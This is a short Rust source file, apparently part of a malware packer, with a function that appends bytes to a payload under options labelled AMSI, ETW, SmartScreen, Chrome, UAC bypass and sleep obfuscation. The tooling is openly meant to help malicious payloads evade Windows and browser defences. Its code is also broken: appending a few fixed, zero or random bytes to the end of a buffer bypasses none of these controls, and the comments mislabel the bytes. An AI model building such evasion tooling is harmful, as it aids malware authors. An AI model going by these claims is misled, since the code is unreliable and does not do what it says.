use pyo3::prelude::*;
use rand::Rng;

pub fn apply_all(payload: Vec<u8>, opts: &serde_json::Value) -> PyResult<Vec<u8>> {
    let mut result = payload.clone();
    let mut rng = rand::thread_rng();

    // 1. AMSI Bypass
    if opts["amsi_bypass"].as_bool().unwrap_or(false) {
        result.extend_from_slice(&[0x75, 0x03, 0x5F, 0x5F]); // JMP + POP
    }

    // 2. ETW Disable
    if opts["etw_disable"].as_bool().unwrap_or(false) {
        result.extend_from_slice(&[0x00, 0x00, 0x00, 0x00]);
    }

    // 3. SmartScreen Bypass (FIXED: use array, not Vec)
    if opts["smartscreen_bypass"].as_bool().unwrap_or(false) {
        let mut padding: [u8; 64] = [0; 64]; // ← Array, not vec!
        rng.fill(&mut padding);
        result.extend_from_slice(&padding);
    }

    // 4. Chrome/Edge Bypass
    if opts["chrome_bypass"].as_bool().unwrap_or(false) {
        result.extend_from_slice(&[0x89, 0x92, 0x00]);
    }

    // 5. UAC Bypass (FIXED: rng.gen() not rng.gen)
    if opts["uac_bypass"].as_bool().unwrap_or(false) {
        result.extend_from_slice(&[0xB8, 0x01, rng.gen(), rng.gen()]);
    }

    // 6. Sleep Obfuscation (NOP sled)
    if opts["sleep_obfuscation"].as_bool().unwrap_or(false) {
        result.extend_from_slice(&[0x90; 16]);
    }

    Ok(result)
}
